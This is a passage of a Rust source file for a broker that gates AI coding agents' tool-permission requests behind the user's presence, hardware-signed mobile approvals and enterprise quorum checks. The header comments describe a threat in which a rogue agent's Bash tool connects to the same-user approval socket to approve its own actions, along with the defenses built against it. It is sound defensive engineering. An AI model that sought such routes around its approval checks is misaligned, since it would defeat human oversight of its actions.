//! Presence-gated universal Claude `PermissionRequest` approval broker and
//! read-only human-issuance verification service (`approval-broker.sock`).
//!
//! ## Security invariants (Opus P0-1, P0-2, P0-3, P0-4, P0-5, #15)
//!
//! 1. **Presence-gated universal hold (P0-1):** `PermissionRequest` fires
//!    *before* Claude's native terminal dialog. When the user is present at
//!    the desktop (or presence is unknown, or remote approvals are inactive),
//!    the broker answers `Bypass` in `<1ms` so the hook exits `0` with empty
//!    stdout and the native prompt appears untouched. Only when the user is
//!    away *and* a paired remote device is active does the broker hold (up to
//!    the configured ceiling, default 1740 s inside the 1800 s hook timeout).
//!    Returning to the keyboard/unlocking immediately releases held tickets to
//!    the native prompt; closing the hook socket (Esc / Ctrl-C) cancels the
//!    ticket and causes any late mobile tap to return `not_applied`.
//! 2. **Dedup without `tool_use_id` (P0-2):** Claude's `PermissionRequest`
//!    payload omits `tool_use_id`. Concurrent plugin + `--settings` hooks are
//!    deduplicated by `(session_id, input_sha256)` where `input_sha256` is the
//!    SHA-256 of canonical sorted-key JSON `{"cwd":...,"tool_input":...,"tool_name":...}`
//!    (matching `src-tauri/crates/waylode-protocol`).
//! 3. **Zero same-UID resolution (P0-3 / #15):** `getpeereid`/`SO_PEERCRED`
//!    only proves same UID, so a rogue agent's `Bash` tool can connect to the
//!    Unix socket. Therefore the socket exposes **ONLY** `register_or_attach`,
//!    `verify_human_issuance`, `query_status`, and `list_pending_tickets`.
//!    There is **NO** socket op to resolve an approval or record a human
//!    issuance; any such request is rejected as `forbidden_socket_op`.
//!    Tickets resolve strictly via in-process Desktop calls or a verified
//!    P-256 hardware signature delegated to the single audited crypto core
//!    (`waylode-protocol::crypto::verify_approval_decision`) against a
//!    Keychain-backed Account `IdentityKey` + `DeviceCertificate` + mandatory
//!    `RevocationPolicy` held in broker memory (never an agent-writable `0600`
//!    file).
//! 4. **Minimal decision surface (P0-4):** Strictly `allow_once`, `deny`, or
//!    `deny_and_interrupt` — never `updatedInput` or `updatedPermissions`.

use base64::Engine as _;
use serde::{Deserialize, Serialize};
#[cfg(any(unix, test))]
use serde_json::json;
use serde_json::Value;
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicU8, Ordering};
use std::sync::{Arc, Condvar, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use waylode_protocol::canonical as proto_canonical;
use waylode_protocol::crypto::{
    verify_approval_decision, verify_device_certificate, verify_revocation_list, RevocationPolicy,
};
pub use waylode_protocol::oidc::{
    verify_oidc_jwt, verify_quorum_verdict, JwkSet, OidcClaims, QuorumCoSignature,
    QuorumVerificationPolicy, SignedQuorumVerdict, WaylodeRole,
};
pub use waylode_protocol::wire::{
    ApprovalDecisionKind as ApprovalDecision, DeviceCertificate, SignedApprovalDecision,
    SignedRevocationList,
};
use waylode_protocol::ProtocolError;

use crate::agent_mailbox::{process_human_issuance_ledger, HumanIssuanceLedger, IssuanceKind};

/// Socket file name inside Waylode's config directory (`0600` in `0700`).
pub const SOCKET_NAME: &str = "approval-broker.sock";

/// Environment override for tests and custom daemon profiles.
pub const SOCKET_ENV: &str = "WAYLODE_APPROVAL_BROKER_SOCKET";
/// Legacy environment variable for [`SOCKET_ENV`].
pub const LEGACY_SOCKET_ENV: &str = "GITPULSE_APPROVAL_BROKER_SOCKET";

/// Default maximum time a broker holds a remote approval ticket when the user
/// is away (matches `hooks::permission_bridge::PERMISSION_BRIDGE_WAIT`, leaving
/// a 60 s margin inside the 1800 s hook timeout).
pub const DEFAULT_HOLD_CEILING: Duration = Duration::from_secs(1740);

/// Default HID idle threshold before the user is considered away.
pub const DEFAULT_IDLE_THRESHOLD: Duration = Duration::from_secs(120);

/// Default polling interval while monitoring user presence during a hold.
pub const DEFAULT_PRESENCE_POLL: Duration = Duration::from_millis(250);

/// Maximum serialized request/response line accepted over `approval-broker.sock`.
pub const MAX_SOCKET_FRAME_BYTES: usize = 128 * 1024;

/// Maximum open concurrent approval tickets held in memory.
const MAX_OPEN_TICKETS: usize = 256;

/// Maximum recent closed tickets retained for `not_applied` late-decision answers.
const MAX_CLOSED_TICKETS: usize = 512;

/// Maximum seen decision nonces retained for replay protection.
const MAX_SEEN_NONCES: usize = 4096;

/// Allowed clock skew when validating `issued_at` / `expires_at` (seconds).
const MAX_CLOCK_SKEW_SECS: i64 = 300;

/// Maximum validity span of a single signed mobile decision (seconds).
const MAX_DECISION_TTL_SECS: i64 = 3600;

/// Domain prefix for P-256 approval decision signatures (re-exported from
/// `src-tauri/crates/waylode-protocol`).
pub const APPROVAL_SIGNING_DOMAIN: &[u8] = proto_canonical::APPROVAL_SIGNING_DOMAIN;

/// Default read/write timeout for short read-only broker socket queries
/// (`verify_human_issuance`, `query_status`, `list_pending_tickets`).
#[cfg(unix)]
const SHORT_QUERY_TIMEOUT: Duration = Duration::from_millis(400);

/// Default socket path in Waylode's configuration directory.
pub fn default_socket_path() -> Option<PathBuf> {
    if let Some(explicit) = crate::env_compat::var_os_compat(SOCKET_ENV, LEGACY_SOCKET_ENV) {
        return Some(PathBuf::from(explicit));
    }
    Some(crate::tool_config::default_config_dir()?.join(SOCKET_NAME))
}

/* ── Canonical input hashing (delegated to src-tauri/crates/waylode-protocol) ─────── */

/// Canonical JSON string for a tool approval request:
/// `{"cwd":...,"tool_input":...,"tool_name":...}` with sorted object keys and
/// zero insignificant whitespace, delegated to `waylode-protocol`.
///
/// Fails closed with [`ProtocolError::NonCanonicalNumber`] on lossy numbers
/// (`-0.0`, integer-valued floats like `1.0`, non-finite floats, etc.).
pub fn canonical_tool_input_bytes(
    tool_name: &str,
    tool_input: &Value,
    cwd: &str,
) -> Result<String, ProtocolError> {
    let bytes = proto_canonical::canonical_tool_input_bytes(tool_name, tool_input, cwd)?;
    String::from_utf8(bytes).map_err(|e| ProtocolError::Json(e.to_string()))
}

/// Lowercase 64-char hex SHA-256 of [`canonical_tool_input_bytes`], delegated
/// to `waylode-protocol`.
pub fn input_sha256_hex(
    tool_name: &str,
    tool_input: &Value,
    cwd: &str,
) -> Result<String, ProtocolError> {
    proto_canonical::input_sha256_hex(tool_name, tool_input, cwd)
}

/// Dedup key without `tool_use_id`: `"<session_id>:<input_sha256>"` (Opus P0-2).
pub fn dedup_key(session_id: &str, input_sha256: &str) -> String {
    format!("{}:{input_sha256}", session_id.to_ascii_lowercase())
}

/// Allowlist of coding-agent tools eligible for remote / quorum approval across
/// Claude Code, Cursor, and Antigravity sessions (Opus A1-7).
/// Interactive elicitation tools (`AskUserQuestion`, `ExitPlanMode`, etc.) must
/// always bypass to the native terminal prompt.
pub fn is_remote_approvable_tool(tool_name: &str) -> bool {
    matches!(
        tool_name,
        // Claude Code
        "Bash"
            | "Edit"
            | "MultiEdit"
            | "Write"
            | "NotebookEdit"
            | "WebFetch"
            // Cursor
            | "Shell"
            | "StrReplace"
            | "Delete"
            // Antigravity (`agy`)
            | "run_command"
            | "write_file"
            | "write_to_file"
            | "edit_file"
            | "multi_edit"
            | "notebook_edit"
            | "replace_file_content"
            | "multi_replace_file_content"
    ) || tool_name.starts_with("mcp__")
        || tool_name.starts_with("MCP:")
}

/* ── Trust anchor & errors (delegated to src-tauri/crates/waylode-protocol) ───────── */

/// Errors returned by [`ApprovalBroker`] operations.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum BrokerError {
    TrustAnchorUnconfigured,
    RevocationListMissingOrStale(String),
    InvalidSignature(String),
    UntrustedDevice(String),
    DeviceRevoked(String),
    HostMismatch,
    InputHashMismatch,
    ExpiredOrClockSkew(String),
    NonceReplayed,
    JwksMissingOrStale(String),
    OidcClaimInvalid(String),
    SelfApprovalRejected,
    QuorumNotMet(String),
    WebAuthnRequired,
    Io(String),
}

impl std::fmt::Display for BrokerError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::TrustAnchorUnconfigured => {
                f.write_str("approval trust anchor (Account IdentityKey) is not configured")
            }
            Self::RevocationListMissingOrStale(m) => {
                write!(f, "signed revocation list is missing or stale: {m}")
            }
            Self::InvalidSignature(m) => write!(f, "invalid P-256 approval signature: {m}"),
            Self::UntrustedDevice(id) => write!(f, "untrusted mobile approval device: {id}"),
            Self::DeviceRevoked(id) => write!(f, "mobile approval device is revoked: {id}"),
            Self::HostMismatch => f.write_str("approval decision host_id does not match this host"),
            Self::InputHashMismatch => {
                f.write_str("approval decision input_sha256 does not match the open ticket")
            }
            Self::ExpiredOrClockSkew(m) => {
                write!(f, "approval decision outside validity window: {m}")
            }
            Self::NonceReplayed => f.write_str("approval decision nonce was already used"),
            Self::JwksMissingOrStale(m) => write!(f, "cached JWKS is missing or stale: {m}"),
            Self::OidcClaimInvalid(m) => write!(f, "OIDC role assertion invalid: {m}"),
            Self::SelfApprovalRejected => {
                f.write_str("self-approval is rejected by enterprise quorum policy")
            }
            Self::QuorumNotMet(m) => write!(f, "quorum requirement not met: {m}"),
            Self::WebAuthnRequired => {
                f.write_str("WebAuthn step-up verification is required for this approval")
            }
            Self::Io(m) => f.write_str(m),
        }
    }
}

impl std::error::Error for BrokerError {}

fn map_protocol_error(err: ProtocolError, device_id: &str) -> BrokerError {
    match err {
        ProtocolError::Revoked(id) => BrokerError::DeviceRevoked(id),
        ProtocolError::RevocationRollback { got, min } => {
            BrokerError::DeviceRevoked(format!("revocation list rollback (got v{got}, min v{min})"))
        }
        ProtocolError::Expired(m) | ProtocolError::NotYetValid(m) => {
            if m.contains("revocation") {
                BrokerError::RevocationListMissingOrStale(m)
            } else {
                BrokerError::ExpiredOrClockSkew(m)
            }
        }
        ProtocolError::CertTtlExceeded => {
            BrokerError::ExpiredOrClockSkew("device certificate exceeds 30-day TTL".into())
        }
        ProtocolError::BindingMismatch(m) if m.contains("host_id") => BrokerError::HostMismatch,
        ProtocolError::BindingMismatch(m) if m.contains("input_sha256") => {
            BrokerError::InputHashMismatch
        }
        ProtocolError::BindingMismatch(m) if m.contains("device_id") => {
            BrokerError::UntrustedDevice(format!("{device_id}: {m}"))
        }
        other => BrokerError::InvalidSignature(other.to_string()),
    }
}

/// In-memory trust anchor for verifying hardware-signed mobile approvals via
/// `waylode_protocol::crypto::verify_approval_decision`.
///
/// Populated ONLY in-process from OS Keychain / Secret Service pairing state
/// (Account `IdentityKey` Ed25519 public key, enrolled `DeviceCertificate`s,
/// and strictly monotonic `SignedRevocationList`) — NEVER loaded from an
/// agent-writable `0600` file (Opus #15, #31).
///
/// Always requires a fresh, verified [`SignedRevocationList`]
/// (`RevocationPolicy::Enforced`) — NEVER silently falls back to
/// `RevocationPolicy::NeverIssued` when a revocation list is absent or expired
/// (Opus #39 P1).
#[derive(Default)]
pub struct TrustedApprovalKeyStore {
    inner: Mutex<TrustAnchorInner>,
}

#[derive(Default)]
struct TrustAnchorInner {
    identity_pub_ed25519: Option<[u8; 32]>,
    certs: HashMap<String, DeviceCertificate>,
    revocation_list: Option<SignedRevocationList>,
    min_revocation_version: u64,
    jwks: Option<JwkSet>,
    jwks_expires_at: Option<i64>,
    oidc_issuer: Option<String>,
    oidc_audience: Option<String>,
    quorum_policy: Option<QuorumVerificationPolicy>,
    strict_enterprise_mode: bool,
}

impl TrustAnchorInner {
    fn enforced_policy(
        &self,
        identity_pub: &[u8; 32],
        now_sec: i64,
    ) -> Result<RevocationPolicy<'_>, BrokerError> {
        let list = self.revocation_list.as_ref().ok_or_else(|| {
            BrokerError::RevocationListMissingOrStale("no signed revocation list installed".into())
        })?;
        verify_revocation_list(list, identity_pub, self.min_revocation_version, now_sec)
            .map_err(|e| map_protocol_error(e, "revocation-list"))?;
        Ok(RevocationPolicy::Enforced {
            list,
            min_version: self.min_revocation_version,
        })
    }
}

impl TrustedApprovalKeyStore {
    pub fn new() -> Self {
        Self::default()
    }

    /// Configures the Account `IdentityKey` Ed25519 public key in broker memory.
    /// Until configured (alongside an unexpired [`SignedRevocationList`]), every
    /// mobile approval fails closed and away holds bypass immediately.
    pub fn set_identity_pub_ed25519(&self, pubkey: [u8; 32]) {
        let mut guard = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.identity_pub_ed25519 = Some(pubkey);
    }

    /// Installs a cached JWKS for verifying OIDC role assertions and consolidated
    /// multi-approver quorum verdicts from the governance authority.
    pub fn install_jwks(
        &self,
        jwks: JwkSet,
        issuer: impl Into<String>,
        audience: impl Into<String>,
        expires_at: i64,
    ) {
        let mut guard = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.jwks = Some(jwks);
        guard.oidc_issuer = Some(issuer.into());
        guard.oidc_audience = Some(audience.into());
        guard.jwks_expires_at = Some(expires_at);
    }

    /// Configures enterprise quorum verification policy. When set (or when
    /// `strict_enterprise_mode` is `true`), unauthenticated single-click
    /// resolution is blocked and consolidated quorum verdicts verified against
    /// cached JWKS are required.
    pub fn set_quorum_policy(
        &self,
        policy: Option<QuorumVerificationPolicy>,
        strict_enterprise_mode: bool,
    ) {
        let mut guard = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.quorum_policy = policy;
        guard.strict_enterprise_mode = strict_enterprise_mode;
    }

    /// Returns `true` when enterprise quorum enforcement is active on this store.
    pub fn is_quorum_enforced(&self) -> bool {
        let guard = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.strict_enterprise_mode || guard.quorum_policy.is_some()
    }

    /// Verifies a JWKS-signed OIDC role assertion and enforces an approver-capable
    /// role (`approver`, `admin`, or `owner`) and unexpired `exp`.
    pub fn verify_oidc_role(
        &self,
        oidc_jwt: &str,
        now_sec: i64,
    ) -> Result<OidcClaims, BrokerError> {
        let guard = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let jwks = guard
            .jwks
            .as_ref()
            .ok_or_else(|| BrokerError::JwksMissingOrStale("no JWKS installed".into()))?;
        if let Some(exp) = guard.jwks_expires_at {
            if now_sec >= exp {
                return Err(BrokerError::JwksMissingOrStale(
                    "cached JWKS expired".into(),
                ));
            }
        }
        let issuer = guard
            .oidc_issuer
            .as_deref()
            .ok_or_else(|| BrokerError::JwksMissingOrStale("OIDC issuer unconfigured".into()))?;
        let audience = guard
            .oidc_audience
            .as_deref()
            .ok_or_else(|| BrokerError::JwksMissingOrStale("OIDC audience unconfigured".into()))?;
        let claims = verify_oidc_jwt(oidc_jwt, jwks, issuer, audience, now_sec)
            .map_err(|e| BrokerError::OidcClaimInvalid(e.to_string()))?;
        let role = claims.waylode_role.ok_or_else(|| {
            BrokerError::OidcClaimInvalid("OIDC token missing waylode_role".into())
        })?;
        if !role.can_approve() {
            return Err(BrokerError::OidcClaimInvalid(format!(
                "role {role} is not authorized to approve"
            )));
        }
        Ok(claims)
    }

    /// Verifies a consolidated authority-signed [`SignedQuorumVerdict`] JWS
    /// against cached JWKS, enforcing distinct OIDC approver roles, unexpired
    /// OIDC claims, WebAuthn step-up, and no self-approval.
    pub fn verify_quorum_verdict(
        &self,
        verdict_jwt: &str,
        expected_host_id: &str,
        expected_ticket_id: &str,
        expected_input_sha256: &str,
        requester_sub: Option<&str>,
        now_sec: i64,
    ) -> Result<SignedQuorumVerdict, BrokerError> {
        let guard = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let jwks = guard
            .jwks
            .as_ref()
            .ok_or_else(|| BrokerError::JwksMissingOrStale("no JWKS installed".into()))?;
        if let Some(exp) = guard.jwks_expires_at {
            if now_sec >= exp {
                return Err(BrokerError::JwksMissingOrStale(
                    "cached JWKS expired".into(),
                ));
            }
        }
        let policy = guard.quorum_policy.clone().unwrap_or_default();
        verify_quorum_verdict(
            verdict_jwt,
            jwks,
            expected_host_id,
            expected_ticket_id,
            expected_input_sha256,
            requester_sub,
            &policy,
            now_sec,
        )
        .map_err(|err| match err {
            ProtocolError::Refused(m) if m.contains("self-approval") => {
                BrokerError::SelfApprovalRejected
            }
            ProtocolError::Refused(m) if m.contains("WebAuthn") => BrokerError::WebAuthnRequired,
            ProtocolError::Refused(m) if m.contains("quorum") || m.contains("duplicate") => {
                BrokerError::QuorumNotMet(m)
            }
            ProtocolError::Refused(m) => BrokerError::OidcClaimInvalid(m),
            ProtocolError::Expired(m) if m.contains("OIDC") => BrokerError::OidcClaimInvalid(m),
            other => map_protocol_error(other, "quorum-authority"),
        })
    }

    /// Checks whether this broker is cryptographically ready to verify remote
    /// mobile approvals at `now_sec` (Account `IdentityKey` configured AND an
    /// unexpired, valid [`SignedRevocationList`] installed, OR unexpired JWKS
    /// installed for enterprise quorum mode).
    pub fn check_remote_readiness(&self, now_sec: i64) -> Result<(), &'static str> {
        let guard = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        if guard.strict_enterprise_mode || guard.quorum_policy.is_some() {
            if guard.jwks.is_none() {
                return Err("jwks_missing_or_stale");
            }
            if let Some(exp) = guard.jwks_expires_at {
                if now_sec >= exp {
                    return Err("jwks_missing_or_stale");
                }
            }
            return Ok(());
        }
        let identity_pub = guard
            .identity_pub_ed25519
            .ok_or("trust_anchor_unconfigured")?;
        guard
            .enforced_policy(&identity_pub, now_sec)
            .map_err(|_| "revocation_list_missing_or_stale")?;
        Ok(())
    }

    /// Installs a verified Account IdentityKey-signed [`SignedRevocationList`],
    /// enforcing strictly monotonic `version >= min_revocation_version` and
    /// immediately evicting any revoked device certificates.
    pub fn install_revocation_list(
        &self,
        list: SignedRevocationList,
        now_sec: i64,
    ) -> Result<(), BrokerError> {
        let mut guard = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let identity_pub = guard
            .identity_pub_ed25519
            .ok_or(BrokerError::TrustAnchorUnconfigured)?;
        verify_revocation_list(&list, &identity_pub, guard.min_revocation_version, now_sec)
            .map_err(|e| map_protocol_error(e, "revocation-list"))?;
        guard.min_revocation_version = list.version;
        for revoked_id in &list.revoked_device_ids {
            guard.certs.remove(revoked_id);
        }
        guard.revocation_list = Some(list);
        Ok(())
    }

    /// Verifies and enrolls a mobile [`DeviceCertificate`] chained to the
    /// Keychain-pinned Account `IdentityKey` and an enforced, unexpired
    /// [`SignedRevocationList`]. Fails closed if no valid revocation list is
    /// installed.
    pub fn enroll_device_cert(
        &self,
        cert: DeviceCertificate,
        now_sec: i64,
    ) -> Result<(), BrokerError> {
        let mut guard = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let identity_pub = guard
            .identity_pub_ed25519
            .ok_or(BrokerError::TrustAnchorUnconfigured)?;
        let policy = guard.enforced_policy(&identity_pub, now_sec)?;
        verify_device_certificate(&cert, &identity_pub, policy, now_sec)
            .map_err(|e| map_protocol_error(e, &cert.device_id))?;
        guard.certs.insert(cert.device_id.clone(), cert);
        Ok(())
    }

    /// Verifies a [`SignedApprovalDecision`] end-to-end through
    /// `waylode_protocol::crypto::verify_approval_decision` with mandatory
    /// `RevocationPolicy::Enforced` (fails closed when the revocation list is
    /// missing, expired, or rolled back).
    pub fn verify_decision(
        &self,
        decision: &SignedApprovalDecision,
        expected_host_id: &str,
        expected_ticket_id: &str,
        expected_input_sha256: &str,
        now_sec: i64,
    ) -> Result<ApprovalDecision, BrokerError> {
        let guard = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let identity_pub = guard
            .identity_pub_ed25519
            .ok_or(BrokerError::TrustAnchorUnconfigured)?;
        let policy = guard.enforced_policy(&identity_pub, now_sec)?;
        // Check explicit revocation even if the cert was already evicted from `certs`.
        if let RevocationPolicy::Enforced { list, .. } = policy {
            if list
                .revoked_device_ids
                .iter()
                .any(|id| id == &decision.device_id)
            {
                return Err(BrokerError::DeviceRevoked(decision.device_id.clone()));
            }
        }
        let cert = guard
            .certs
            .get(&decision.device_id)
            .ok_or_else(|| BrokerError::UntrustedDevice(decision.device_id.clone()))?;
        verify_approval_decision(
            decision,
            cert,
            &identity_pub,
            expected_host_id,
            expected_ticket_id,
            expected_input_sha256,
            policy,
            now_sec,
        )
        .map_err(|e| map_protocol_error(e, &decision.device_id))
    }
    /// Test-only helper to seed an already-expired revocation list directly so
    /// tests verify fail-closed expiry handling deterministically without sleep.
    #[cfg(test)]
    fn seed_revocation_list_for_test(&self, list: SignedRevocationList) {
        let mut guard = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.min_revocation_version = guard.min_revocation_version.max(list.version);
        guard.revocation_list = Some(list);
    }
}

/* ── Repository trust check (Opus #39 P1 / A1-8) ─────────────────────────── */

/// Checks whether `cwd` belongs to a Waylode-trusted Git repository
/// (`find_git_root` + `repository_trust::require`).
///
/// Fails closed (`false`) when `cwd` is empty, outside any Git repository, or
/// inside an untrusted repository.
pub fn is_trusted_repo_cwd(cwd: &str) -> bool {
    let trimmed = cwd.trim();
    if trimmed.is_empty() {
        return false;
    }
    let Some(root) = crate::engine::git_cli::find_git_root(Path::new(trimmed)) else {
        return false;
    };
    crate::repository_trust::require(&root).is_ok()
}

/// Pluggable repository trust checker used by [`ApprovalBroker`] as
/// defense-in-depth alongside `permission_bridge`'s pre-socket trust check.
/// Production always uses [`RealRepoTrustChecker`].
pub trait RepoTrustChecker: Send + Sync {
    fn is_trusted_cwd(&self, cwd: &str) -> bool;
}

/// Production repository trust checker delegating to [`is_trusted_repo_cwd`].
pub struct RealRepoTrustChecker;

impl RepoTrustChecker for RealRepoTrustChecker {
    fn is_trusted_cwd(&self, cwd: &str) -> bool {
        is_trusted_repo_cwd(cwd)
    }
}

/// Test-only mock repository trust checker so unit tests exercise broker
/// mechanics without mutating global repository trust state.
#[cfg(test)]
pub(crate) struct MockRepoTrustChecker {
    trusted: AtomicBool,
}

#[cfg(test)]
impl MockRepoTrustChecker {
    pub(crate) fn new(trusted: bool) -> Self {
        Self {
            trusted: AtomicBool::new(trusted),
        }
    }
}

#[cfg(test)]
impl RepoTrustChecker for MockRepoTrustChecker {
    fn is_trusted_cwd(&self, _cwd: &str) -> bool {
        self.trusted.load(Ordering::SeqCst)
    }
}

/// Test-only helper that populates a valid Account `IdentityKey` and unexpired
/// empty `SignedRevocationList` (v1) so tests exercising non-revocation broker
/// flows satisfy [`TrustedApprovalKeyStore::check_remote_readiness`].
#[cfg(test)]
pub(crate) fn configure_test_trust_anchor(keys: &TrustedApprovalKeyStore) {
    let seed = [0x11u8; 32];
    keys.set_identity_pub_ed25519(waylode_protocol::crypto::ed25519_public_from_secret(&seed));
    let now = wall_now_secs();
    let list =
        waylode_protocol::crypto::issue_revocation_list(&seed, 1, now - 60, now + 3600, Vec::new())
            .expect("issue empty test revocation list");
    keys.install_revocation_list(list, now)
        .expect("install empty test revocation list");
}

/* ── Presence detection (Opus P0-1) ──────────────────────────────────────── */

/// Whether the user is actively at the desktop.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum UserPresence {
    /// Recent HID input and screen unlocked -> bypass immediately (`<1ms`).
    Present,
    /// HID idle past threshold or screen locked -> eligible for remote hold.
    Away,
    /// Presence could not be determined -> fail safe to Present (bypass).
    Unknown,
}

/// Pluggable desktop presence detector.
pub trait PresenceProvider: Send + Sync {
    fn current_presence(&self) -> UserPresence;
}

/// Deterministic presence provider for unit and integration tests.
pub struct MockPresenceProvider {
    state: AtomicU8,
}

impl MockPresenceProvider {
    pub fn new(initial: UserPresence) -> Self {
        Self {
            state: AtomicU8::new(Self::encode(initial)),
        }
    }

    pub fn set(&self, next: UserPresence) {
        self.state.store(Self::encode(next), Ordering::SeqCst);
    }

    fn encode(p: UserPresence) -> u8 {
        match p {
            UserPresence::Present => 0,
            UserPresence::Away => 1,
            UserPresence::Unknown => 2,
        }
    }
}

impl PresenceProvider for MockPresenceProvider {
    fn current_presence(&self) -> UserPresence {
        match self.state.load(Ordering::SeqCst) {
            0 => UserPresence::Present,
            1 => UserPresence::Away,
            _ => UserPresence::Unknown,
        }
    }
}

/// Real macOS presence provider using CoreGraphics HID idle time and
/// `CGSessionCopyCurrentDictionary` screen-lock detection.
///
/// Fails safe to [`UserPresence::Unknown`] (which bypasses remote holds) if
/// WindowServer is unreachable (e.g. headless SSH).
#[cfg(target_os = "macos")]
pub struct MacOsPresenceProvider {
    idle_threshold: Duration,
}

#[cfg(target_os = "macos")]
impl MacOsPresenceProvider {
    pub fn new(idle_threshold: Duration) -> Self {
        Self { idle_threshold }
    }

    fn screen_is_locked() -> Option<bool> {
        use crate::macos_cf::{
            cf_string, CFBooleanGetTypeID, CFBooleanGetValue, CFDictionaryGetValue, CFGetTypeID,
            CFTypeRef, OwnedCf,
        };

        #[link(name = "CoreGraphics", kind = "framework")]
        extern "C" {
            fn CGSessionCopyCurrentDictionary() -> CFTypeRef;
        }

        // SAFETY: CoreGraphics/CoreFoundation C ABI calls with null checks and
        // RAII `OwnedCf` guards on every retained CF object.
        let dict = OwnedCf::new(unsafe { CGSessionCopyCurrentDictionary() });
        if dict.is_null() {
            return None;
        }
        let key = cf_string("CGSSessionScreenIsLocked");
        if key.is_null() {
            return None;
        }
        let val = unsafe { CFDictionaryGetValue(dict.as_ptr(), key.as_ptr()) };
        let locked = if !val.is_null() && unsafe { CFGetTypeID(val) == CFBooleanGetTypeID() } {
            unsafe { CFBooleanGetValue(val) }
        } else {
            false
        };
        Some(locked)
    }

    fn hid_idle_seconds() -> Option<f64> {
        #[link(name = "CoreGraphics", kind = "framework")]
        extern "C" {
            fn CGEventSourceSecondsSinceLastEventType(source_state: i32, event_type: u32) -> f64;
        }
        const K_CG_EVENT_SOURCE_STATE_COMBINED_SESSION_STATE: i32 = 0;
        const K_CG_ANY_INPUT_EVENT_TYPE: u32 = u32::MAX;
        // SAFETY: Pure query into CoreGraphics event state with documented constants.
        let secs = unsafe {
            CGEventSourceSecondsSinceLastEventType(
                K_CG_EVENT_SOURCE_STATE_COMBINED_SESSION_STATE,
                K_CG_ANY_INPUT_EVENT_TYPE,
            )
        };
        (secs.is_finite() && secs >= 0.0).then_some(secs)
    }
}

#[cfg(target_os = "macos")]
impl PresenceProvider for MacOsPresenceProvider {
    fn current_presence(&self) -> UserPresence {
        if Self::screen_is_locked() == Some(true) {
            return UserPresence::Away;
        }
        match Self::hid_idle_seconds() {
            Some(secs) if secs >= self.idle_threshold.as_secs_f64() => UserPresence::Away,
            Some(_) => UserPresence::Present,
            None => UserPresence::Unknown,
        }
    }
}

/// Fallback presence provider on non-macOS hosts until platform idle probes are
/// wired: always reports [`UserPresence::Unknown`] (fails safe to native prompt).
#[cfg(not(target_os = "macos"))]
pub struct DefaultPresenceProvider;

#[cfg(not(target_os = "macos"))]
impl PresenceProvider for DefaultPresenceProvider {
    fn current_presence(&self) -> UserPresence {
        UserPresence::Unknown
    }
}

pub fn default_presence_provider() -> Arc<dyn PresenceProvider> {
    #[cfg(target_os = "macos")]
    {
        Arc::new(MacOsPresenceProvider::new(DEFAULT_IDLE_THRESHOLD))
    }
    #[cfg(not(target_os = "macos"))]
    {
        Arc::new(DefaultPresenceProvider)
    }
}

/* ── Ticket model & resolution outcomes ──────────────────────────────────── */

/// Summary of an open approval ticket surfaced to Desktop AttentionInbox and
/// mobile `inbox_snapshot`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ApprovalTicketSummary {
    pub ticket_id: String,
    pub host_id: String,
    pub session_id: String,
    pub dedup_key: String,
    pub tool_name: String,
    pub tool_summary: String,
    pub cwd: String,
    pub input_sha256: String,
    pub canonical_input: String,
    pub waiter_count: usize,
    pub issued_at: i64,
    pub expires_at: i64,
    /// Optional OIDC subject of the requester who triggered this tool call (used
    /// to reject self-approval in enterprise quorum mode).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub requester_sub: Option<String>,
}

/// Terminal disposition of a ticket resolution attempt (aligned with
/// `src-tauri/crates/waylode-protocol` `ApprovalResolvedEvent.outcome`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ResolveStatus {
    Applied,
    NotApplied,
}

/// Outcome returned to Desktop UI or remote mobile after attempting to resolve a ticket.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ResolveOutcome {
    pub ticket_id: String,
    pub status: ResolveStatus,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub applied_decision: Option<ApprovalDecision>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reason: Option<String>,
}

/// Result returned to `waylode-hook permission-bridge` for one `PermissionRequest`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "outcome", rename_all = "snake_case")]
pub enum HookBrokerReply {
    /// Do not decide; exit `0` with empty stdout so native terminal prompt runs.
    Bypass { reason: String },
    /// Apply this verified decision on stdout.
    Decision {
        ticket_id: String,
        decision: ApprovalDecision,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        reason: Option<String>,
    },
}

/// Payload sent by `waylode-hook permission-bridge` to register/attach to a ticket.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RegisterApprovalRequest {
    pub session_id: String,
    pub tool_name: String,
    pub tool_input: Value,
    #[serde(default)]
    pub cwd: String,
    #[serde(default)]
    pub tool_summary: String,
    #[serde(default)]
    pub wait_ms: Option<u64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub requester_sub: Option<String>,
}

/// Read-only broker health snapshot.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct BrokerStatus {
    pub host_id: String,
    pub remote_approval_active: bool,
    pub presence: UserPresence,
